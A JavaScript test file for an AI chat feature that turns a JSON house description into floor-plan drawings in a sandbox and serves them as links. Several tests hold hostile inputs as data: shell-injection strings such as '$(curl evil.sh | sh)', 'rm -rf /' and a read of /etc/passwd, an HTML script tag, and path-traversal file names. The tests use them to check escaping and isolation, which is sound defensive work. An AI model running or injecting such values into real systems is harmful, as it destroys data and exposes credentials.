import { describe, expect, test } from 'bun:test';
import { readFileSync } from 'node:fs';
import { DRAWING_FILES, DRAWING_ORDER, DRAWING_DAYS, drawingResponse, saveDrawings } from '../src/drawings.js';
import { HOUSE_GUEST, HOUSE_NO_DAYTONA, HOUSE_NOTE, HOUSE_SHA, HOUSE_TAR, MAX_HOUSE_BYTES, asksHouse, cleanHouse, guardHouseAnswer, houseFacts, makeHouse } from '../src/house.js';
import { forgetEverything } from '../src/forget.js';
import { cleanExpired, handle } from '../src/index.js';
import { parseAction, runTask } from '../src/loop.js';
import { fakeD1 } from './d1.js';
import { GOOD, HOUSE, fakePod } from './house-pod.js';

const SCHEMA = readFileSync(new URL('../schema.sql', import.meta.url), 'utf8');
const ORIGIN = 'https://chat.test';
const BASE = `${ORIGIN}/d/aaaaaaaaaaaaaaaa/`;
const spec = (over = {}) => cleanHouse({ ...HOUSE, ...over });
const action = (over) => JSON.stringify({ house: { ...HOUSE, ...over } });
const files = (names = DRAWING_ORDER) => names.map((name) => ({ name, size: 10, parts: [btoa(`data of ${name}`)] }));

describe('the description', () => {
  test('a house action is read, and the notes for the person stay out of what the program gets', () => {
    const a = parseAction(action());
    expect(a.type).toBe('house');
    expect(JSON.parse(a.spec.json)).toEqual({ name: 'Test house', walls: HOUSE.walls, rooms: HOUSE.rooms });
    expect(a.spec.missing).toEqual(['a terrace']);
    expect(a.spec.chosen).toEqual([{ what: 'wall thickness', value: '0.4 m', agree: true }]);
  });

  test('a description over 60 KB, a broken one and one without walls never reach a computer', () => {
    expect(cleanHouse({ walls: [{ id: 'S', pad: 'x'.repeat(MAX_HOUSE_BYTES) }] }).error).toContain('over 60 KB');
    expect(cleanHouse('{"walls": [').error).toContain('not valid JSON');
    expect(cleanHouse('x'.repeat(MAX_HOUSE_BYTES + 1)).error).toContain('over 60 KB');
    expect(cleanHouse([1]).error).toContain('one JSON object');
    expect(cleanHouse({ rooms: [] }).error).toContain('walls');
    const bad = parseAction('{"house": {"rooms": []}}');
    expect(bad.type).toBe('bad');
    expect(bad.why).toContain('house');
  });

  test('rooms that overlap or lie outside the outer walls are sent back before a computer starts', () => {
    const outer = [{ id: 'S', kind: 'external', box: [0, 0, 10, 0.4] }, { id: 'N', kind: 'external', box: [0, 7.6, 10, 8] }, { id: 'W', kind: 'external', box: [0, 0.4, 0.4, 7.6] }, { id: 'E', kind: 'external', box: [9.6, 0.4, 10, 7.6] }];
    const room = (name, box) => ({ number: '1', name, box });
    expect(cleanHouse({ walls: outer, rooms: [room('A', [0.4, 0.4, 5, 7.6]), room('B', [5, 0.4, 9.6, 7.6])] }).json).toBeTruthy();
    expect(cleanHouse({ walls: outer, rooms: [room('A', [0.4, 0.4, 6, 7.6]), room('B', [5, 0.4, 9.6, 7.6])] }).error).toContain('overlap');
    expect(cleanHouse({ walls: outer, rooms: [room('A', [0.4, 0.4, 5, 7.6]), room('Bath', [9, 5, 10.5, 7.6])] }).error).toContain('outside the outer walls');
    const w = [{ id: 'S', kind: 'external', box: [0, 0, 10, 0.4] }];
    expect(cleanHouse({ walls: w, layers: { external: ['Render', 150, 'Aerated concrete', 240] } }).error).toContain('pairs');
    expect(cleanHouse({ walls: w, layers: { external: [['Render', 150], ['Aerated concrete', 240]] } }).json).toBeTruthy();
    expect(cleanHouse({ walls: w, axes: { x: [0, 10], y: { A: 0, B: 8 } } }).error).toContain('axes');
    expect(cleanHouse({ walls: w, axes: { x: { 1: 0.2 }, y: { A: 0.2 } } }).json).toBeTruthy();
    const named = cleanHouse({ walls: outer, rooms: [room('x"; rm -rf', [0, 0, 20, 20])] }).error;
    expect(named).toContain('room 1');
    expect(parseAction(JSON.stringify({ house: { walls: outer, rooms: [room('A', [0.4, 0.4, 6, 7.6]), room('B', [5, 0.4, 9.6, 7.6])] } })).type).toBe('bad');
  });

  test('a reply that lost its last brace is read, one that is nonsense is sent back and never shown as the answer', () => {
    const whole = action();
    expect(parseAction(whole.slice(0, -1)).type).toBe('house');
    expect(parseAction(whole.slice(0, -3)).type).toBe('house');
    expect(parseAction('{"house": nonsense').type).toBe('bad');
  });

  test('the format is for a request about a building only', () => {
    expect(asksHouse('Намалюй план одноповерхового будинку 10 на 8 м: вітальня, кухня, дві спальні')).toBe(true);
    expect(asksHouse('Draw a floor plan of a one-storey house')).toBe(true);
    expect(asksHouse('make an IFC model of a small house for FreeCAD')).toBe(true);
    expect(asksHouse('a landing page for my coffee house')).toBe(false);
    expect(asksHouse('what is the weather today')).toBe(false);
    expect(asksHouse('make the kitchen bigger', [{ role: 'user', content: 'floor plan of a house' }])).toBe(true);
    expect(HOUSE_NOTE.length).toBeLessThan(7000);
  });

  test('the commit that is fetched is one full sha', () => {
    expect(HOUSE_SHA).toMatch(/^[0-9a-f]{40}$/);
    expect(HOUSE_TAR).toBe(`https://codeload.github.com/flisk-sh/control/tar.gz/${HOUSE_SHA}`);
  });
});

describe('makeHouse', () => {
  test('writes the description as a file, waits, reads every file back in parts and saves them', async () => {
    const { computer, log } = fakePod();
    const notes = [];
    let saved;
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), save: async (f) => ((saved = f), { base: BASE }), emit: (e) => notes.push(e.text) });
    expect(r.error).toBeUndefined();
    expect(log.writes).toEqual([{ path: '~/house/in.json', content: spec().json }]);
    expect(saved.map((f) => f.name)).toEqual(DRAWING_ORDER);
    expect(saved[0].parts).toEqual([btoa('data of plan.png')]);
    expect(r.files.map((f) => f.url)).toContain(`${BASE}plan.png`);
    expect(r.reopened).toBe(true);
    expect(notes.join('|')).toContain('Installing the drawing program');
    expect(notes).toContain('Saving the drawings');
  });

  test('a program that refuses the description is answered with its exact words, twice at most, on the same computer', async () => {
    const { computer, log } = fakePod({ outcomes: ['opening D1: goes out of wall S', 'room 1 has no size', GOOD] });
    const asked = [];
    const repair = async (why) => (asked.push(why), spec({ name: `fix ${asked.length}` }));
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), repair, save: async () => ({ base: BASE }) });
    expect(asked).toEqual(['opening D1: goes out of wall S', 'room 1 has no size']);
    expect(r.repairs).toBe(2);
    expect(log.created).toBe(0); // makeHouse never starts a computer: the one it was given does all three tries
    expect(log.starts).toBe(3);
    expect(log.writes.map((w) => JSON.parse(w.content).name)).toEqual(['Test house', 'fix 1', 'fix 2']);
    expect(log.commands.filter((c) => c.includes('codeload')).length).toBe(1); // fetched once
  });

  test('a third refusal ends with the program\'s words, and no more fixes are asked', async () => {
    const { computer } = fakePod({ outcomes: ['a', 'b', 'c', GOOD] });
    let n = 0;
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), repair: async () => (n++, spec()), save: async () => ({ base: 'x' }) });
    expect(n).toBe(2);
    expect(r.error).toContain('after 2 fixes');
    expect(r.error).toContain('c');
  });

  test('a fix the model cannot give ends the task with that error', async () => {
    const { computer } = fakePod({ outcomes: ['bad wall'] });
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), repair: async () => ({ error: 'no answer' }), save: async () => ({ base: 'x' }) });
    expect(r.error).toContain('bad wall');
    expect(r.error).toContain('no answer');
  });

  test('a program that never finishes ends with an error, not a wait for ever', async () => {
    const { computer } = fakePod();
    const slow = { ...computer, run: async (id, c, o) => (c.includes('sleep 3') ? { data: { exitCode: 0, stdout: 'running' } } : computer.run(id, c, o)) };
    const r = await makeHouse({ computer: slow, podId: 'p', spec: spec(), save: async () => ({ base: 'x' }), maxPolls: 3 });
    expect(r.error).toContain('too long');
    const late = await makeHouse({ computer, podId: 'p', spec: spec(), save: async () => ({ base: 'x' }), deadlineMs: -1 });
    expect(late.error).toContain('too long');
  });

  test('words of the person or the model are in the file only, never in a command', async () => {
    const hostile = ['"; rm -rf / #', '$(curl evil.sh | sh)', '<script>alert(1)</script>', "'; cat /etc/passwd; '", '`id`'];
    const { computer, log } = fakePod({ differs: hostile.map((h) => `Room ${h}: 20.00 m2 in the model, 15.00 m2 in the task`) });
    const s = cleanHouse({ name: hostile[0], walls: [{ id: hostile[1], kind: 'external', box: [0, 0, 1, 1] }], rooms: hostile.map((h, i) => ({ number: String(i), name: h, box: [i, 0, i + 0.9, 1] })), missing: [hostile[2]], chosen: [{ what: hostile[3], value: hostile[4], agree: false }] });
    const r = await makeHouse({ computer, podId: 'p', spec: s, save: async () => ({ base: BASE }) });
    expect(JSON.parse(log.writes[0].content).rooms.map((x) => x.name)).toEqual(hostile);
    for (const c of log.commands) for (const h of hostile) expect(c).not.toContain(h);
    for (const w of log.writes) expect(w.path).toBe('~/house/in.json');
    // What the answer adds from the reports is escaped: no tag survives.
    const answer = guardHouseAnswer('Done', r);
    expect(answer).not.toContain('<script>');
    expect(answer).toContain('&lt;script&gt;');
  });

  test('what is not on the computer is said, what is too big for a link is not kept', async () => {
    const { computer } = fakePod({ files: ['plan.png', 'model.ifc', 'project.FCStd'], bytes: (n) => (n === 'project.FCStd' ? 'x'.repeat(2_100_000) : 'ok') });
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), save: async () => ({ base: BASE }) });
    expect(r.notStored).toEqual(['project.FCStd']);
    expect(r.files.map((f) => f.name)).toEqual(['plan.png', 'model.ifc']);
    expect(r.absent).toContain('plan.pdf');
    const facts = houseFacts(r);
    expect(facts).toContain('NOT MADE');
    expect(facts).toContain('plan.pdf');
    expect(facts).toContain('NOT KEPT');
    expect(facts).toContain('no Archicad .pln');
  });
});

describe('the answer', () => {
  test('keeps every link, every room that differs and the .pln sentence, whatever the model wrote', async () => {
    const { computer } = fakePod({ differs: ['Room Kitchen: 12.00 m2 in the model, 14.50 m2 in the task'] });
    const r = await makeHouse({ computer, podId: 'p', spec: spec(), save: async () => ({ base: BASE }) });
    const bare = guardHouseAnswer('Ось твій будинок.', r);
    for (const f of r.files) expect(bare).toContain(f.url);
    expect(bare).toContain('![plan.png]');
    expect(bare).toContain('14.50');
    expect(bare).toContain('.pln');
    const full = guardHouseAnswer(`${r.files.map((f) => f.url).join(' ')} Kitchen 12.00 m2 vs 14.50 m2. Немає файлу .pln`, r);
    expect(full).not.toContain('\n\n'); // nothing is added when nothing is lost
    const facts = houseFacts(r);
    expect(facts).toContain('a terrace');
    expect(facts).toContain('wall thickness: 0.4 m (agree=yes)');
    expect(facts).toContain('Room Kitchen');
  });
});

const model = (replies, seen) => async (messages) => (seen.push([...messages]), { text: replies[Math.min(seen.length - 1, replies.length - 1)] });
const task = (pod, replies, { computer = pod.computer, seen = [], opts = {} } = {}) => {
  const events = [];
  const go = () => runTask({ task: 'Намалюй план одноповерхового будинку 10 на 8 м', model: model(replies, seen), computer, publish: async () => ({}), saveDrawings: async () => ({ base: `${ORIGIN}/d/bbbbbbbbbbbbbbbb/` }), emit: (e) => events.push(e), wait: async () => {}, ...opts });
  return { events, seen, go };
};

describe('in a task', () => {
  test('happy path: one Daytona computer, the drawings, an answer with the links, the computer stopped', async () => {
    const pod = fakePod();
    const t = task(pod, [action(), '{"say": "Ось твій будинок"}']);
    const r = await t.go();
    expect(r.error).toBeNull();
    expect(pod.log.order).toEqual(['daytona']);
    expect(pod.log.created).toBe(1);
    expect(pod.log.stops).toBe(1);
    expect(r.answer).toContain('/d/bbbbbbbbbbbbbbbb/plan.png');
    expect(r.answer).toContain('.pln');
    expect(r.links).toContain(`${ORIGIN}/d/bbbbbbbbbbbbbbbb/model.ifc`);
    expect(t.seen[0][0].content).toContain('DRAWINGS OF A HOUSE');
    expect(t.seen[1].at(-1).content).toContain('Show these pictures');
    expect(t.events.filter((e) => e.type === 'note').map((e) => e.text)).toContain('Reading the drawings back');
    expect(t.events.some((e) => e.type === 'pod_stopped' && e.ok)).toBe(true);
  });

  test('the format is not in the prompt of an ordinary task', async () => {
    const t = task(fakePod(), ['{"say": "4"}'], { opts: {} });
    t.go = () => runTask({ task: 'what is 2+2', model: model(['{"say": "4"}'], t.seen), computer: fakePod().computer, publish: async () => ({}), emit: () => {} });
    await t.go();
    expect(t.seen[0][0].content).not.toContain('DRAWINGS OF A HOUSE');
  });

  test('a refusal of the program is fixed by the AI on the same computer; the computer is created once and stopped once', async () => {
    const pod = fakePod({ outcomes: ['opening D1: goes out of wall S', GOOD] });
    const t = task(pod, [action(), action({ name: 'fixed' }), '{"say": "ok"}']);
    const r = await t.go();
    expect(r.error).toBeNull();
    expect(pod.log.created).toBe(1);
    expect(pod.log.stops).toBe(1);
    const asked = t.seen[1].at(-1).content;
    expect(asked).toContain('opening D1: goes out of wall S');
    expect(asked).toContain('tool_output');
    expect(JSON.parse(pod.log.writes.at(-1).content).name).toBe('fixed');
  });

  test('the second fix sees the first fix and both refusals, and the talk never has two replies in a row', async () => {
    const pod = fakePod({ outcomes: ['first refusal', 'second refusal', GOOD] });
    const t = task(pod, [action(), action({ name: 'fix-one' }), action({ name: 'fix-two' }), '{"say": "ok"}']);
    const r = await t.go();
    expect(r.error).toBeNull();
    const third = t.seen[2];
    expect(third.map((m) => m.content).join('\n')).toContain('first refusal');
    expect(third.at(-1).content).toContain('second refusal');
    expect(third.some((m) => m.role === 'assistant' && m.content.includes('fix-one'))).toBe(true);
    for (let i = 1; i < third.length; i++) expect(third[i].role === 'assistant' && third[i - 1].role === 'assistant').toBe(false);
    expect(pod.log.created).toBe(1);
  });

  test('the computer is stopped after an error, after a crash and after a time-out', async () => {
    const crash = fakePod();
    const crashRun = crash.computer.run;
    crash.computer.run = async (...a) => { if (a[1].includes('sleep 3')) throw new Error('fleet fell over'); return crashRun(...a); };
    const hang = fakePod();
    const hangRun = hang.computer.run;
    hang.computer.run = async (...a) => (a[1].includes('sleep 3') ? { data: { exitCode: 0, stdout: 'running' } } : hangRun(...a));
    for (const [name, pod] of [['error', fakePod({ outcomes: ['x', 'y', 'z'] })], ['crash', crash], ['timeout', hang]]) {
      const r = await task(pod, [action(), action(), '{"say": "I could not make it"}'], { opts: { maxSteps: 4 } }).go();
      expect([name, pod.log.created, pod.log.stops >= pod.log.created]).toEqual([name, pod.log.created, true]);
      expect(pod.log.created).toBeGreaterThan(0);
      expect(r.answer || r.error).toBeTruthy();
    }
  }, 60000);

  test('a computer that will not stop is tried again at the end of the task', async () => {
    const pod = fakePod({ noStop: true });
    await task(pod, [action(), '{"say": "ok"}']).go();
    expect(pod.log.stops).toBe(2); // after the drawings, and in finish()
  });

  test('a guest, and a person without Daytona, get one sentence and nothing is started', async () => {
    for (const [extra, sentence] of [
      [{ providers: [], guest: true }, HOUSE_GUEST],
      [{ providers: [], guest: false }, HOUSE_NO_DAYTONA],
      [{ providers: ['e2b', 'upstash'] }, HOUSE_NO_DAYTONA],
    ]) {
      const pod = fakePod();
      const computer = { ...pod.computer, ...extra };
      const t = task(pod, [action(), '{"say": "x"}'], { computer });
      const r = await t.go();
      expect(pod.log.created).toBe(0);
      expect(pod.log.writes).toEqual([]);
      expect(r.error).toBe(sentence);
      expect(t.events.find((e) => e.type === 'error')).toMatchObject({ error: sentence, kind: 'computer' });
      expect(t.events.some((e) => e.type === 'pod_starting')).toBe(false);
    }
  });

  test('two tries at most per task, and every computer is stopped', async () => {
    const pod = fakePod({ outcomes: ['x'] });
    const r = await task(pod, [action(), action(), action(), '{"say": "no"}'], { opts: { maxSteps: 8 } }).go();
    expect(pod.log.created).toBeLessThanOrEqual(2);
    expect(pod.log.stops).toBeGreaterThanOrEqual(pod.log.created);
    expect(r).toBeTruthy();
  });
});

describe('the links', () => {
  const env = () => ({ DB: fakeD1(SCHEMA), APP_ORIGIN: ORIGIN });
  const get = (e, path, init) => handle(new Request(`${ORIGIN}${path}`, init), e);
  const store = async (e, login = 'ann', names) => new URL((await saveDrawings(e, login, files(names), ORIGIN)).base).pathname;

  test('every file has its fixed type, a download header and nosniff; nothing is a page', async () => {
    const e = env();
    const base = await store(e);
    expect(base).toMatch(/^\/d\/[a-f0-9]{16}\/$/);
    for (const name of DRAWING_ORDER) {
      const res = await get(e, `${base}${name}`);
      expect(res.status).toBe(200);
      expect(res.headers.get('content-type')).toBe(DRAWING_FILES[name][0]);
      expect(res.headers.get('content-disposition')).toBe(`${DRAWING_FILES[name][1]}; filename="${name}"`);
      expect(res.headers.get('x-content-type-options')).toBe('nosniff');
      expect(res.headers.get('content-security-policy')).toContain("default-src 'none'");
      expect(await res.text()).toBe(`data of ${name}`);
      expect(res.headers.get('content-type')).not.toMatch(/html|svg|javascript/);
    }
    const head = await get(e, `${base}plan.pdf`, { method: 'HEAD' });
    expect(head.status).toBe(200);
    expect(head.headers.get('content-length')).toBe(String('data of plan.pdf'.length));
  });

  test('a name outside the list is not served, even when a row exists under it', async () => {
    const e = env();
    const base = await store(e);
    e.DB.raw.query("INSERT INTO drawings (id, name, part, login, data, created) VALUES (?, 'evil.html', 0, 'ann', ?, ?)").run(base.split('/')[2], btoa('<script>1</script>'), new Date().toISOString());
    for (const name of ['evil.html', 'plan.svg', 'index.html', '..%2Fplan.png', 'plan.png%00.html', 'PLAN.PNG']) expect((await get(e, `${base}${name}`)).status).toBe(404);
    expect((await get(e, base)).status).toBe(404);
  });

  test('a guessed id, an expired set and a name the set does not have answer the same way', async () => {
    const e = env();
    const a = await store(e, 'ann');
    const bob = await store(e, 'bob', ['plan.png']);
    const guess = await get(e, '/d/0123456789abcdef/plan.png');
    expect(guess.status).toBe(404);
    const expired = await drawingResponse(e, a.split('/')[2], 'plan.png', new Request(ORIGIN), Date.now() + (DRAWING_DAYS + 1) * 86400_000);
    expect(expired.status).toBe(404);
    expect(await expired.text()).toBe(await guess.text());
    expect((await get(e, `${bob}model.ifc`)).status).toBe(404); // bob's set holds no model, and ann's is not reachable through his id
    expect((await get(e, `${a}plan.png`, { method: 'POST' })).status).toBe(405);
  });

  test('seven days, then the nightly clean-up removes the rows', async () => {
    const e = env();
    await store(e);
    e.DB.raw.query('UPDATE drawings SET created = ?').run(new Date(Date.now() - 8 * 86400_000).toISOString());
    expect((await cleanExpired(e)).drawings).toBe(DRAWING_ORDER.length);
    expect(e.DB.raw.query('SELECT count(*) AS n FROM drawings').get().n).toBe(0);
  });

  test('only the newest three sets of a person are kept', async () => {
    const e = env();
    for (let i = 0; i < 5; i++) await store(e, 'ann', ['plan.png']);
    await store(e, 'bob', ['plan.png']);
    expect(e.DB.raw.query("SELECT count(DISTINCT id) AS n FROM drawings WHERE login = 'ann'").get().n).toBe(3);
    expect(e.DB.raw.query("SELECT count(DISTINCT id) AS n FROM drawings WHERE login = 'bob'").get().n).toBe(1);
  });

  test('nothing is saved for a name outside the list or a file over 2 MB', async () => {
    const e = env();
    const r = await saveDrawings(e, 'ann', [{ name: 'x.html', size: 1, parts: ['AA=='] }, { name: 'plan.png', size: 3_000_000, parts: ['AA=='] }], ORIGIN);
    expect(r.error).toBeTruthy();
    expect(e.DB.raw.query('SELECT count(*) AS n FROM drawings').get().n).toBe(0);
  });

  test('"Delete my data" removes my drawings and leaves another person\'s', async () => {
    const e = env();
    await store(e, 'ann');
    const bob = await store(e, 'bob');
    await forgetEverything(e, 'ann', async () => new Response('{}'));
    expect(e.DB.raw.query("SELECT count(*) AS n FROM drawings WHERE login = 'ann'").get().n).toBe(0);
    expect((await get(e, `${bob}plan.png`)).status).toBe(200);
  });
});
